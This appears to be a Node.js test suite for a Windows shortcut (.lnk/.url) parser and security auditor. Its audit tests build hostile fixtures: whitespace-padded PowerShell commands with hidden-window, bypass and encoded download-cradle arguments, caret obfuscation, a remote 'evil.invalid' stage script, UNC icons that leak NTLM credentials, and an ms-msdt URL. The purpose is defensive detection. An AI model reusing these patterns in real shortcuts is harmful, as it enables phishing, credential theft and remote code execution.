// LnkAssistant Web — Comprehensive Node.js ESM test suite for lnk_parser.js
import test from 'node:test';
import assert from 'node:assert/strict';

import {
  LNK_SIGNATURE,
  LEGACY_ENCODINGS,
  RISK_LEVEL_NAMES,
  sha256Hex,
  filetimeToIsoUtc,
  decodeDosDateTime,
  formatMftReference,
  decodeGuid,
  decodeUuidV1,
  detectOverlayMagic,
  hasEnvVar,
  formatHotKey,
  parseHotKey,
  effectiveCommand,
  detectLegacyEncodings,
  parseLnk,
  isUrlBytes,
  parseUrl,
  generateUrl,
  parseShortcut,
  generateLnk,
  sanitizeLnk,
  diffReports,
  exportJson,
  exportMarkdown,
  buildSampleTrackerBlock,
  createDemoSample,
} from './lnk_parser.js';

// --- Binary Builder Helpers for Forensic Fixtures ---
class RawBuilder {
  constructor() {
    this.parts = [];
    this.len = 0;
  }
  bytes(arr) {
    const u8 = arr instanceof Uint8Array ? arr : new Uint8Array(arr);
    this.parts.push(u8);
    this.len += u8.length;
    return this;
  }
  zeros(n) {
    return n > 0 ? this.bytes(new Uint8Array(n)) : this;
  }
  u8(v) {
    return this.bytes([v & 0xff]);
  }
  u16(v) {
    return this.bytes([v & 0xff, (v >>> 8) & 0xff]);
  }
  u32(v) {
    return this.bytes([v & 0xff, (v >>> 8) & 0xff, (v >>> 16) & 0xff, (v >>> 24) & 0xff]);
  }
  u64(vBig) {
    const buf = new Uint8Array(8);
    new DataView(buf.buffer).setBigUint64(0, BigInt(vBig), true);
    return this.bytes(buf);
  }
  ascii(str) {
    return this.bytes(Array.from(str, (ch) => ch.charCodeAt(0) & 0xff));
  }
  utf16le(str) {
    const buf = new Uint8Array(str.length * 2);
    for (let i = 0; i < str.length; i++) {
      const c = str.charCodeAt(i);
      buf[i * 2] = c & 0xff;
      buf[i * 2 + 1] = (c >>> 8) & 0xff;
    }
    return this.bytes(buf);
  }
  toUint8Array() {
    const out = new Uint8Array(this.len);
    let pos = 0;
    for (const p of this.parts) {
      out.set(p, pos);
      pos += p.length;
    }
    return out;
  }
}

function encodeDosDate(year, month, day) {
  return (((year - 1980) & 0x7f) << 9) | ((month & 0x0f) << 5) | (day & 0x1f);
}

function encodeDosTime(hour, minute, second) {
  return ((hour & 0x1f) << 11) | ((minute & 0x3f) << 5) | ((Math.floor(second / 2)) & 0x1f);
}

function appendExtraBlocksAndOverlay(baseLnkBytes, extraBlocks = [], overlayBytes = null) {
  // Strip trailing 4-byte terminal block from generated .lnk
  const out = new RawBuilder();
  out.bytes(baseLnkBytes.subarray(0, baseLnkBytes.length - 4));
  for (const blk of extraBlocks) out.bytes(blk);
  out.u32(0); // Terminal block
  if (overlayBytes) out.bytes(overlayBytes);
  return out.toUint8Array();
}

function assertValidSpans(report, bytes, label = 'report') {
  assert.ok(Array.isArray(report.sections) && report.sections.length > 0, `${label}: expected sections`);
  for (const sec of report.sections) {
    if (sec.span !== null) {
      assert.ok(Number.isInteger(sec.span.offset), `${label}/${sec.title}: span.offset integer`);
      assert.ok(Number.isInteger(sec.span.length), `${label}/${sec.title}: span.length integer`);
      assert.ok(sec.span.offset >= 0, `${label}/${sec.title}: span.offset >= 0`);
      assert.ok(sec.span.length > 0, `${label}/${sec.title}: span.length > 0`);
      assert.ok(
        sec.span.offset + sec.span.length <= bytes.length,
        `${label}/${sec.title}: span (${sec.span.offset}+${sec.span.length}) <= ${bytes.length}`
      );
    }
    for (const f of sec.fields) {
      if (f.span !== null) {
        assert.ok(Number.isInteger(f.span.offset), `${label}/${sec.title}/${f.name}: span.offset integer`);
        assert.ok(Number.isInteger(f.span.length), `${label}/${sec.title}/${f.name}: span.length integer`);
        assert.ok(f.span.offset >= 0, `${label}/${sec.title}/${f.name}: span.offset >= 0`);
        assert.ok(f.span.length > 0, `${label}/${sec.title}/${f.name}: span.length > 0`);
        assert.ok(
          f.span.offset + f.span.length <= bytes.length,
          `${label}/${sec.title}/${f.name}: span (${f.span.offset}+${f.span.length}) <= ${bytes.length}`
        );
      }
    }
  }
}

function findField(report, sectionTitle, fieldName) {
  const sec = report.sections.find((s) => s.title === sectionTitle);
  assert.ok(sec, `Expected section "${sectionTitle}"`);
  const f = sec.fields.find((x) => x.name === fieldName);
  assert.ok(f, `Expected field "${fieldName}" in section "${sectionTitle}"`);
  return f;
}

// =========================================================================
// 1. Round-Trips: Drive, Relative, UNC, %ENV% target + icon, runAsAdmin, hotKey
// =========================================================================
test('Round-trip: Drive path with negative iconIndex, Maximized window, and hotkey', () => {
  const hk = parseHotKey('Ctrl + Alt + N');
  assert.equal(hk, 0x064e);
  assert.equal(formatHotKey(hk), 'Ctrl + Alt + N');

  const bytes = generateLnk({
    target: 'C:/Windows/System32/notepad.exe', // forward slashes normalized
    workingDir: 'C:/Users/Alice/Notes',
    arguments: '"Weekly notes.txt"',
    description: 'Open weekly notes — 日本語テスト',
    icon: 'C:\\Windows\\System32\\shell32.dll',
    iconIndex: -101,
    show: 3,
    hotKey: hk,
    directory: false,
    runAsAdmin: false,
  });

  const rep = parseShortcut(bytes, { fileName: 'Weekly.lnk' });
  assert.equal(rep.format, 'lnk');
  assert.equal(rep.link.target, 'C:\\Windows\\System32\\notepad.exe');
  assert.equal(rep.link.workingDir, 'C:\\Users\\Alice\\Notes');
  assert.equal(rep.link.arguments, '"Weekly notes.txt"');
  assert.equal(rep.link.description, 'Open weekly notes — 日本語テスト');
  assert.equal(rep.link.icon, 'C:\\Windows\\System32\\shell32.dll');
  assert.equal(rep.link.iconIndex, -101);
  assert.equal(rep.link.show, 3);
  assert.equal(rep.link.hotKey, 0x064e);
  assert.equal(rep.link.hotKeyText, 'Ctrl + Alt + N');
  assert.equal(rep.link.directory, false);
  assert.equal(rep.link.runAsAdmin, false);
  assert.equal(rep.effectiveCommand, 'C:\\Windows\\System32\\notepad.exe "Weekly notes.txt"');
  assert.equal(rep.fileSize, bytes.length);
  assert.equal(rep.fileSha256, sha256Hex(bytes));
  assertValidSpans(rep, bytes, 'drive');
});

test('Round-trip: Relative target with Minimized window and Function hotkey', () => {
  const hk = parseHotKey('Ctrl + Shift + F12');
  assert.equal(formatHotKey(hk), 'Ctrl + Shift + F12');

  const bytes = generateLnk({
    target: '..\\PortableApp\\tool.exe',
    workingDir: '..\\PortableApp',
    arguments: '--mode fast',
    description: 'Portable tool',
    icon: '..\\PortableApp\\tool.exe',
    iconIndex: 2,
    show: 7,
    hotKey: hk,
    directory: false,
    runAsAdmin: false,
  });

  const rep = parseLnk(bytes);
  assert.equal(rep.link.target, '..\\PortableApp\\tool.exe');
  assert.equal(rep.sources.relativePath, '..\\PortableApp\\tool.exe');
  assert.equal(rep.sources.linkInfo, '');
  assert.equal(rep.sources.idList, '');
  assert.equal(rep.link.show, 7);
  assert.equal(rep.link.hotKey, hk);
  assert.equal(rep.link.hotKeyText, 'Ctrl + Shift + F12');
  assert.equal(rep.audit.level, 0);
  assertValidSpans(rep, bytes, 'relative');
});

test('Round-trip: UNC file and UNC directory targets', () => {
  const fileBytes = generateLnk({
    target: '\\\\fileserver\\shared\\docs\\Plan 2026.pdf',
    description: 'Shared plan',
    directory: false,
  });
  const fileRep = parseLnk(fileBytes);
  assert.equal(fileRep.link.target, '\\\\fileserver\\shared\\docs\\Plan 2026.pdf');
  assert.equal(fileRep.link.directory, false);
  assert.equal(fileRep.effectiveCommand, '"\\\\fileserver\\shared\\docs\\Plan 2026.pdf"');
  assertValidSpans(fileRep, fileBytes, 'unc-file');

  const dirBytes = generateLnk({
    target: '\\\\fileserver\\shared\\Reports',
    description: 'Reports share',
    directory: true,
  });
  const dirRep = parseLnk(dirBytes);
  assert.equal(dirRep.link.target, '\\\\fileserver\\shared\\Reports');
  assert.equal(dirRep.link.directory, true);
  assertValidSpans(dirRep, dirBytes, 'unc-dir');
});

test('Round-trip: %ENV% target + %ENV% icon + runAsAdmin (RunAsUser)', () => {
  assert.equal(hasEnvVar('%SystemRoot%\\System32\\cmd.exe'), true);
  assert.equal(hasEnvVar('C:\\Windows\\notepad.exe'), false);

  const bytes = generateLnk({
    target: '%SystemRoot%\\System32\\cmd.exe',
    workingDir: '%USERPROFILE%',
    arguments: '/k echo Admin',
    description: 'Elevated Shell',
    icon: '%SystemRoot%\\System32\\imageres.dll',
    iconIndex: 73,
    show: 1,
    hotKey: parseHotKey('Ctrl + Alt + T'),
    directory: false,
    runAsAdmin: true,
  });

  const rep = parseLnk(bytes);
  assert.equal(rep.link.target, '%SystemRoot%\\System32\\cmd.exe');
  assert.equal(rep.sources.envTarget, '%SystemRoot%\\System32\\cmd.exe');
  assert.equal(rep.link.icon, '%SystemRoot%\\System32\\imageres.dll');
  assert.equal(rep.sources.envIcon, '%SystemRoot%\\System32\\imageres.dll');
  assert.equal(rep.link.runAsAdmin, true);
  assert.ok((rep.flags & 0x00002000) !== 0, 'RunAsUser flag bit set');
  assert.ok((rep.flags & 0x00000200) !== 0, 'ExpString flag bit set');
  assert.ok((rep.flags & 0x02000000) !== 0, 'PreferEnvironmentPath flag bit set');
  assert.ok((rep.flags & 0x00004000) !== 0, 'ExpIcon flag bit set');
  assert.equal(rep.link.hotKeyText, 'Ctrl + Alt + T');
  assertValidSpans(rep, bytes, 'env-admin');
});

test('Hotkey helpers cover special keys and None', () => {
  assert.equal(formatHotKey(0), 'None');
  assert.equal(parseHotKey('None'), 0);
  assert.equal(formatHotKey(parseHotKey('Alt + 5')), 'Alt + 5');
  assert.equal(formatHotKey(parseHotKey('Ctrl + Num Lock')), 'Ctrl + Num Lock');
  assert.equal(formatHotKey(parseHotKey('Shift + Scroll Lock')), 'Shift + Scroll Lock');
});

// =========================================================================
// 2. TrackerDataBlock (0xa0000003) UUIDv1 Forensics
// =========================================================================
test('TrackerDataBlock UUIDv1 decodes Machine ID, MAC, UTC timestamp, and clock sequence', () => {
  const unixMs = 1718454645123; // 2024-06-15T12:30:45.123Z
  const tracker = buildSampleTrackerBlock(
    'FINANCE-PC04',
    [0x00, 0x50, 0x56, 0xc0, 0x00, 0x08],
    unixMs,
    0x1234
  );
  const base = generateLnk({ target: 'C:\\Tools\\report.exe' });
  const bytes = appendExtraBlocksAndOverlay(base, [tracker]);

  const rep = parseLnk(bytes);
  assert.equal(rep.tracker.valid, true);
  assert.equal(rep.tracker.machineId, 'FINANCE-PC04');
  assert.equal(rep.tracker.macAddress, '00:50:56:c0:00:08');
  assert.equal(rep.tracker.multicastOrLocal, false);
  assert.equal(rep.tracker.createdUtc, new Date(unixMs).toISOString());
  assert.equal(rep.tracker.clockSequence, 0x1234);

  assert.equal(findField(rep, 'Extra data', 'Machine ID').value, 'FINANCE-PC04');
  assert.equal(findField(rep, 'Extra data', 'Tracker MAC (UUIDv1)').value, '00:50:56:c0:00:08');
  assert.equal(findField(rep, 'Extra data', 'Tracker timestamp (UTC)').value, '2024-06-15T12:30:45.123Z');
  assert.equal(findField(rep, 'Extra data', 'Tracker clock sequence').value, String(0x1234));
  assertValidSpans(rep, bytes, 'tracker-v1');
});

test('TrackerDataBlock detects local/multicast MAC and differing Birth UUIDv1', () => {
  // Build custom 96-byte TrackerDataBlock where DroidObject != BirthObject and MAC has local bit (0x02)
  const blk = new RawBuilder();
  blk.u32(96).u32(0xa0000003).u32(88).u32(0);
  blk.ascii('HOST-B02').zeros(8); // 16 bytes machine ID

  const writeV1 = (unixMs, clk, mac) => {
    const ts = (BigInt(unixMs) + 12219292800000n) * 10000n;
    blk.u32(Number(ts & 0xffffffffn) >>> 0);
    blk.u16(Number((ts >> 32n) & 0xffffn));
    blk.u16(Number(((ts >> 48n) & 0x0fffn) | 0x1000n));
    blk.u8(0x80 | ((clk >> 8) & 0x3f));
    blk.u8(clk & 0xff);
    blk.bytes(mac);
  };

  blk.bytes(new Uint8Array(16).fill(1)); // DroidVolume
  writeV1(1720000000000, 0x0222, [0x02, 0xaa, 0xbb, 0xcc, 0xdd, 0xee]); // DroidObject (local bit set)
  blk.bytes(new Uint8Array(16).fill(2)); // BirthVolume
  writeV1(1700000000000, 0x0111, [0x00, 0x11, 0x22, 0x33, 0x44, 0x55]); // BirthObject (different MAC & time)

  const base = generateLnk({ target: 'C:\\Tools\\app.exe' });
  const bytes = appendExtraBlocksAndOverlay(base, [blk.toUint8Array()]);
  const rep = parseLnk(bytes);

  assert.equal(rep.tracker.valid, true);
  assert.equal(rep.tracker.machineId, 'HOST-B02');
  assert.equal(rep.tracker.macAddress, '02:aa:bb:cc:dd:ee');
  assert.equal(rep.tracker.multicastOrLocal, true);
  assert.equal(rep.tracker.birthMacAddress, '00:11:22:33:44:55');
  assert.equal(rep.tracker.birthCreatedUtc, new Date(1700000000000).toISOString());
  assert.match(findField(rep, 'Extra data', 'Tracker MAC (UUIDv1)').value, /\(local\/random\)/);
  assert.equal(findField(rep, 'Extra data', 'Birth MAC (UUIDv1)').value, '00:11:22:33:44:55');
  assert.equal(findField(rep, 'Extra data', 'Birth timestamp (UTC)').value, new Date(1700000000000).toISOString());
  assertValidSpans(rep, bytes, 'tracker-birth-diff');

  // Verify non-v1 GUID returns isV1: false
  const v4Bytes = new Uint8Array(16);
  v4Bytes[7] = 0x40; // version 4
  v4Bytes[8] = 0x80; // RFC4122 variant
  assert.equal(decodeUuidV1(decodeGuid(v4Bytes, 0)).isV1, false);
});

// =========================================================================
// 3. Shell Item 0xbeef0004 MFT Reference & DOS Timestamps
// =========================================================================
test('Shell Item 0xbeef0004 decodes MFT reference, DOS created/accessed/modified timestamps, and long/localized names', () => {
  // Direct unit checks
  assert.equal(decodeDosDateTime(encodeDosDate(2025, 3, 15), encodeDosTime(14, 30, 22)), '2025-03-15T14:30:22');
  assert.equal(decodeDosDateTime(0, 0), '');
  assert.equal(formatMftReference((42n << 48n) | 123456n), 'Entry #123456 (seq 42)');

  // Build 0xbeef0004 version 9 extension block
  const ext = new RawBuilder();
  const longName = 'Invoice_March_2025.pdf';
  const locName = 'March Invoice';
  // Header layout for v9:
  // 0: u16 extSize (patched)
  // 2: u16 version = 9
  // 4: u32 sig = 0xbeef0004
  // 8: u16 cDate, 10: u16 cTime
  // 12: u16 aDate, 14: u16 aTime
  // 16: u16 unk1 (0x002e), 18: u16 unk2 (0)
  // 20: u64 MFT reference
  // 28: u64 unknown (0)
  // 36: u16 localizedNameSize (non-zero => hasLocalized = true)
  // 38: u32 v8 field (0)
  // 42: u32 v9 field (0)
  // 46: UTF-16LE longName + \0, then UTF-16LE locName + \0
  ext.u16(0); // placeholder extSize
  ext.u16(9); // version 9
  ext.u32(0xbeef0004);
  ext.u16(encodeDosDate(2025, 3, 10)).u16(encodeDosTime(9, 15, 4));
  ext.u16(encodeDosDate(2025, 3, 16)).u16(encodeDosTime(18, 45, 10));
  ext.u16(0x002e).u16(0);
  ext.u64((42n << 48n) | 123456n);
  ext.u64(0n);
  ext.u16(locName.length); // non-zero hasLocalized
  ext.u32(0); // v8 extra
  ext.u32(0); // v9 extra
  ext.utf16le(longName).u16(0);
  ext.utf16le(locName).u16(0);
  const extBytes = ext.toUint8Array();
  extBytes[0] = extBytes.length & 0xff;
  extBytes[1] = (extBytes.length >>> 8) & 0xff;

  // Build 0x32 ANSI file shell item containing short name + 0xbeef0004 extension
  const fileItem = new RawBuilder();
  fileItem.u16(0); // placeholder item size
  fileItem.u8(0x32).u8(0); // file item (ANSI)
  fileItem.u32(4096); // file size
  fileItem.u16(encodeDosDate(2025, 3, 15)).u16(encodeDosTime(14, 30, 22)); // DOS modified
  fileItem.u16(0x20); // file attributes (Archive)
  fileItem.ascii('INVOIC~1.PDF').u8(0); // 13 bytes -> offset 14+13 = 27 (odd)
  fileItem.u8(0); // pad to even offset 28
  const extOffsetInItem = fileItem.len;
  fileItem.bytes(extBytes);
  fileItem.u16(extOffsetInItem); // trailing offset-to-extension u16
  const fileItemBytes = fileItem.toUint8Array();
  fileItemBytes[0] = fileItemBytes.length & 0xff;
  fileItemBytes[1] = (fileItemBytes.length >>> 8) & 0xff;

  // Build IDList: Root (My Computer) + Volume (C:\) + fileItem + terminator 0x0000
  const idList = new RawBuilder();
  idList.bytes([
    0x14, 0x00, 0x1f, 0x50, 0xe0, 0x4f, 0xd0, 0x20, 0xea, 0x3a,
    0x69, 0x10, 0xa2, 0xd8, 0x08, 0x00, 0x2b, 0x30, 0x30, 0x9d,
  ]);
  idList.u16(25).u8(0x2f).ascii('C:\\').zeros(19);
  idList.bytes(fileItemBytes);
  idList.u16(0); // IDList terminator
  const idListBytes = idList.toUint8Array();

  // Build full minimal .lnk with HasLinkTargetIDList (0x01) + Unicode (0x80)
  const lnk = new RawBuilder();
  lnk.bytes(LNK_SIGNATURE);
  lnk.u32(0x81); // IDList | Unicode
  lnk.u32(0x20); // Archive
  lnk.zeros(28); // timestamps + target size
  lnk.u32(0).u32(1).u16(0).zeros(10); // iconIndex, show=1, hotKey=0, reserved
  lnk.u16(idListBytes.length).bytes(idListBytes);
  lnk.u32(0); // terminal block

  const lnkBytes = lnk.toUint8Array();
  const rep = parseLnk(lnkBytes);

  assert.equal(rep.link.target, 'C:\\Invoice_March_2025.pdf');
  assert.equal(findField(rep, 'Target ID list', 'Root folder').value, 'My Computer');
  assert.equal(findField(rep, 'Target ID list', 'Volume').value, 'C:\\');
  assert.equal(findField(rep, 'Target ID list', 'Item modified (INVOIC~1.PDF)').value, '2025-03-15T14:30:22');
  assert.equal(findField(rep, 'Target ID list', 'Extension created').value, '2025-03-10T09:15:04');
  assert.equal(findField(rep, 'Target ID list', 'Extension accessed').value, '2025-03-16T18:45:10');
  assert.equal(findField(rep, 'Target ID list', 'MFT reference').value, 'Entry #123456 (seq 42)');
  assert.equal(findField(rep, 'Target ID list', 'Short name').value, 'INVOIC~1.PDF');
  assert.equal(findField(rep, 'Target ID list', 'Long name').value, 'Invoice_March_2025.pdf');
  assert.equal(findField(rep, 'Target ID list', 'Localized name').value, 'March Invoice');
  assertValidSpans(rep, lnkBytes, 'beef0004');
});

// =========================================================================
// 4. Security Audit Rules
// =========================================================================
test('Security audit: CVE-2025-9491 padding (Critical & High) + LOLBin + Base64 + Hidden Window', () => {
  const critBytes = generateLnk({
    target: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',
    arguments:
      ' '.repeat(90) +
      '-w hidden -ep bypass -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA',
    show: 7,
  });
  const critRep = parseLnk(critBytes);
  const rules = new Set(critRep.audit.findings.map((f) => f.ruleId));
  assert.ok(rules.has('CVE-2025-9491'), 'CVE-2025-9491 triggered');
  assert.ok(rules.has('LOLBIN_EXEC'), 'LOLBIN_EXEC triggered');
  assert.ok(rules.has('OBFUSCATED_ARGS'), 'OBFUSCATED_ARGS triggered');
  assert.ok(rules.has('HIDDEN_WINDOW'), 'HIDDEN_WINDOW triggered');
  assert.equal(critRep.audit.levelName, 'Critical');
  assert.equal(critRep.audit.findings.find((f) => f.ruleId === 'CVE-2025-9491').severity, 4);

  // Moderate run (>=15 spaces, <30) triggers High (severity 3)
  const highPadBytes = generateLnk({
    target: 'C:\\Program Files\\Vendor\\app.exe',
    arguments: ' '.repeat(18) + '--silent',
  });
  const highPadRep = parseLnk(highPadBytes);
  const padFinding = highPadRep.audit.findings.find((f) => f.ruleId === 'CVE-2025-9491');
  assert.ok(padFinding, 'Moderate padding triggers CVE-2025-9491');
  assert.equal(padFinding.severity, 3);

  // Caret obfuscation in cmd.exe
  const obfBytes = generateLnk({
    target: 'C:\\Windows\\System32\\cmd.exe',
    arguments: '/c p^o^w^e^r^s^h^e^l^l whoami',
  });
  const obfRep = parseLnk(obfBytes);
  assert.ok(obfRep.audit.findings.some((f) => f.ruleId === 'OBFUSCATED_ARGS'));
  assert.ok(obfRep.audit.findings.some((f) => f.ruleId === 'LOLBIN_EXEC'));
});

test('Security audit: NTLM icon leak, Remote payload, Icon & double-extension masquerade, Relative traversal, RunAsAdmin', () => {
  const bytes = generateLnk({
    target: '\\\\198.51.100.5\\share\\loader.exe',
    arguments: 'https://evil.invalid/stage.ps1',
    icon: '\\\\198.51.100.5\\icons\\pdf.ico',
    runAsAdmin: true,
  });
  const rep = parseLnk(bytes, { fileName: 'Annual_Report.pdf.lnk' });
  const rules = new Set(rep.audit.findings.map((f) => f.ruleId));
  assert.ok(rules.has('NTLM_ICON_LEAK'));
  assert.ok(rules.has('REMOTE_PAYLOAD'));
  assert.ok(rules.has('ICON_MASQUERADE'));
  assert.ok(rules.has('RUN_AS_ADMIN'));

  // Benign exe masquerading via shell32.dll icon (no double extension)
  const masqIconBytes = generateLnk({
    target: 'C:\\Temp\\runner.exe',
    icon: 'C:\\Windows\\System32\\shell32.dll',
    iconIndex: 1,
  });
  const masqIconRep = parseLnk(masqIconBytes, { fileName: 'Runner.lnk' });
  assert.ok(masqIconRep.audit.findings.some((f) => f.ruleId === 'ICON_MASQUERADE'));

  // Deep relative traversal
  const relBytes = generateLnk({
    target: '..\\..\\..\\..\\Windows\\System32\\cmd.exe',
  });
  const relRep = parseLnk(relBytes);
  assert.ok(relRep.audit.findings.some((f) => f.ruleId === 'RELATIVE_TRAVERSAL'));
});

test('Security audit: TARGET_MISMATCH across LinkInfo vs EnvironmentDataBlock', () => {
  const base = generateLnk({ target: 'C:\\Windows\\System32\\notepad.exe' });
  // Craft 788-byte EnvironmentVariableDataBlock (0xa0000001) pointing to powershell.exe
  const envTarget = 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe';
  const envBlk = new RawBuilder();
  envBlk.u32(788).u32(0xa0000001);
  envBlk.ascii(envTarget).zeros(260 - envTarget.length);
  envBlk.utf16le(envTarget).zeros((260 - envTarget.length) * 2);

  const bytes = appendExtraBlocksAndOverlay(base, [envBlk.toUint8Array()]);
  const rep = parseLnk(bytes);
  assert.equal(rep.sources.linkInfo, 'C:\\Windows\\System32\\notepad.exe');
  assert.equal(rep.sources.envTarget, envTarget);
  assert.ok(rep.audit.findings.some((f) => f.ruleId === 'TARGET_MISMATCH'));
  assertValidSpans(rep, bytes, 'target-mismatch');
});

test('Security audit & magic detection: Trailing overlays (PE, ZIP, PowerShell, Nested LNK, Unknown)', () => {
  const base = generateLnk({ target: 'C:\\Windows\\System32\\notepad.exe' });

  const peOverlay = new TextEncoder().encode('MZ\x90\x00\x03\x00\x00\x00PE_DEMO');
  const peLnk = appendExtraBlocksAndOverlay(base, [], peOverlay);
  const peRep = parseLnk(peLnk);
  assert.equal(peRep.trailingOffset, base.length);
  assert.equal(peRep.trailingSize, peOverlay.length);
  assert.equal(peRep.overlayMagic, 'PE Executable (MZ)');
  assert.equal(peRep.overlaySha256, sha256Hex(peOverlay));
  const peFinding = peRep.audit.findings.find((f) => f.ruleId === 'TRAILING_OVERLAY');
  assert.ok(peFinding && peFinding.severity === 4);
  assertValidSpans(peRep, peLnk, 'pe-overlay');

  assert.equal(detectOverlayMagic(new Uint8Array([0x50, 0x4b, 0x03, 0x04, 0x14])), 'ZIP / Office Archive (PK)');
  assert.equal(detectOverlayMagic(new TextEncoder().encode('function Invoke-Demo { powershell }')), 'PowerShell / Script Text');
  assert.equal(detectOverlayMagic(base), 'Nested Shell Link (LNK)');
  assert.equal(detectOverlayMagic(new Uint8Array([0x01, 0x02, 0xfe, 0xff, 0x00, 0x99])), 'Unknown Binary');

  const binOverlayLnk = appendExtraBlocksAndOverlay(base, [], new Uint8Array([0x01, 0x02, 0xfe, 0xff]));
  const binRep = parseLnk(binOverlayLnk);
  const binFinding = binRep.audit.findings.find((f) => f.ruleId === 'TRAILING_OVERLAY');
  assert.ok(binFinding && binFinding.severity === 2);
});

// =========================================================================
// 5. Sanitizer & Demo Samples
// =========================================================================
test('Built-in demo samples parse cleanly with valid spans and expected risk levels', () => {
  for (const [kind, minLevel, maxLevel] of [
    ['benign', 0, 0],
    ['cve2025', 4, 4],
    ['forensic', 1, 3],
    ['url', 3, 4],
  ]) {
    const sample = createDemoSample(kind);
    const rep = parseShortcut(sample.bytes, { fileName: sample.fileName });
    assert.ok(
      rep.audit.level >= minLevel && rep.audit.level <= maxLevel,
      `Sample ${kind}: expected level in [${minLevel}, ${maxLevel}], got ${rep.audit.level}`
    );
    assertValidSpans(rep, sample.bytes, `demo-${kind}`);
  }
});

test('sanitizeLnk removes tracker, trailing overlay, whitespace padding, and remote UNC icon', () => {
  const sample = createDemoSample('cve2025');
  const dirty = parseShortcut(sample.bytes, { fileName: sample.fileName });
  assert.equal(dirty.tracker.valid, true);
  assert.ok(dirty.trailingSize > 0);
  assert.ok(dirty.audit.findings.some((f) => f.ruleId === 'CVE-2025-9491'));
  assert.ok(dirty.audit.findings.some((f) => f.ruleId === 'NTLM_ICON_LEAK'));

  const sanitized = sanitizeLnk(dirty);
  assert.ok(sanitized.actions.length >= 4);

  const clean = parseShortcut(sanitized.bytes, { fileName: 'clean.lnk' });
  assert.equal(clean.tracker.valid, false);
  assert.equal(clean.trailingSize, 0);
  assert.equal(clean.link.icon, '');
  assert.ok(!clean.audit.findings.some((f) => f.ruleId === 'CVE-2025-9491'));
  assert.ok(!clean.audit.findings.some((f) => f.ruleId === 'NTLM_ICON_LEAK'));
  assert.ok(!clean.audit.findings.some((f) => f.ruleId === 'TRAILING_OVERLAY'));
  assert.ok(clean.audit.score < dirty.audit.score);
  assertValidSpans(clean, sanitized.bytes, 'sanitized');
});

// =========================================================================
// 6. .url Parsing, Generation & Security Audit
// =========================================================================
test('.url generation, parsing, Modified FILETIME decoding, UTF-16LE, and byte spans', () => {
  const generated = generateUrl({
    url: 'https://example.com/docs/guide',
    workingDir: 'C:\\Users\\Public',
    iconFile: 'C:\\Windows\\System32\\url.dll',
    iconIndex: 0,
    hotKey: 0x0647,
  });
  assert.equal(isUrlBytes(generated, 'guide.url'), true);

  const rep = parseShortcut(generated, { fileName: 'guide.url' });
  assert.equal(rep.format, 'url');
  assert.equal(rep.link.target, 'https://example.com/docs/guide');
  assert.equal(rep.link.workingDir, 'C:\\Users\\Public');
  assert.equal(rep.link.icon, 'C:\\Windows\\System32\\url.dll');
  assert.equal(rep.link.hotKey, 0x0647);
  assert.equal(rep.audit.level, 0);
  assertValidSpans(rep, generated, 'url-generated');

  // Parse .url with UTF-8 BOM, blank lines, Modified= hex FILETIME, and custom section
  // FILETIME for 2024-01-01T00:00:00.000Z: (1704067200000 + 11644473600000) * 10000 = 133485408000000000n
  const ft = (1704067200000n + 11644473600000n) * 10000n;
  const ftBytes = new Uint8Array(8);
  new DataView(ftBytes.buffer).setBigUint64(0, ft, true);
  const modHex = Array.from(ftBytes, (b) => b.toString(16).padStart(2, '0')).join('').toUpperCase() + '00';
  assert.equal(filetimeToIsoUtc(ft), '2024-01-01T00:00:00.000Z');

  const rawText =
    '\uFEFF[InternetShortcut]\r\n\r\nURL=https://example.com/portal\r\nModified=' +
    modHex +
    '\r\n[Custom]\r\nOwner=SecOps\r\n';
  const rawBytes = new TextEncoder().encode(rawText);
  const parsed = parseUrl(rawBytes, { fileName: 'portal.url' });
  assert.equal(parsed.modifiedUtc, '2024-01-01T00:00:00.000Z');
  assert.equal(parsed.urlShortcut.extraFields['[Custom] Owner'], 'SecOps');
  assertValidSpans(parsed, rawBytes, 'url-bom-blank');

  // Verify the byte span of URL line actually slices to the URL line text!
  const urlField = findField(parsed, 'Internet Shortcut (.url)', 'URL');
  const slicedUrlLine = new TextDecoder().decode(
    rawBytes.subarray(urlField.span.offset, urlField.span.offset + urlField.span.length)
  );
  assert.equal(slicedUrlLine, 'URL=https://example.com/portal');

  // UTF-16LE .url
  const u16Content = '[InternetShortcut]\r\nURL=https://utf16.example.org\r\n';
  const u16 = new RawBuilder().bytes([0xff, 0xfe]).utf16le(u16Content).toUint8Array();
  const u16Rep = parseUrl(u16, { fileName: 'u16.url' });
  assert.equal(u16Rep.encoding, 'utf-16le');
  assert.equal(u16Rep.link.target, 'https://utf16.example.org');
  assertValidSpans(u16Rep, u16, 'url-utf16');
});

test('.url security audit flags dangerous schemes, local/UNC files, remote icons, exec downloads, and double extensions', () => {
  const msdt = generateUrl({ url: 'ms-msdt:/id PCWDiagnostic /skip force' });
  const msdtRep = parseUrl(msdt, { fileName: 'help.url' });
  assert.ok(msdtRep.audit.findings.some((f) => f.ruleId === 'URL_DANGEROUS_SCHEME'));
  assert.equal(msdtRep.audit.levelName, 'Critical');

  const risky = generateUrl({
    url: 'file://198.51.100.10/drop/setup.exe',
    iconFile: '\\\\198.51.100.10\\drop\\doc.ico',
  });
  const riskyRep = parseUrl(risky, { fileName: 'Invoice.pdf.url' });
  const rules = new Set(riskyRep.audit.findings.map((f) => f.ruleId));
  assert.ok(rules.has('URL_LOCAL_FILE'));
  assert.ok(rules.has('NTLM_ICON_LEAK'));
  assert.ok(rules.has('URL_EXEC_DOWNLOAD'));
  assert.ok(rules.has('ICON_MASQUERADE'));
});

// =========================================================================
// 7. Diff Engine & Export Helpers
// =========================================================================
test('diffReports computes changed/same/added/removed counts and scoreDelta', () => {
  const sample = createDemoSample('cve2025');
  const repA = parseShortcut(sample.bytes, { fileName: sample.fileName });
  const san = sanitizeLnk(repA);
  const repB = parseShortcut(san.bytes, { fileName: 'clean.lnk' });

  const sameDiff = diffReports(repA, repA);
  assert.equal(sameDiff.changedCount, 0);
  assert.equal(sameDiff.scoreDelta, 0);

  const delta = diffReports(repA, repB);
  assert.ok(delta.changedCount > 0);
  assert.ok(delta.scoreDelta < 0, `Expected negative risk score delta, got ${delta.scoreDelta}`);
  assert.equal(delta.rows.find((r) => r.field === 'Tracker Machine ID').status, 'removed');
  assert.equal(delta.rows.find((r) => r.field === 'Icon Location').status, 'removed');
  assert.equal(delta.rows.find((r) => r.field === 'Arguments').status, 'changed');
});

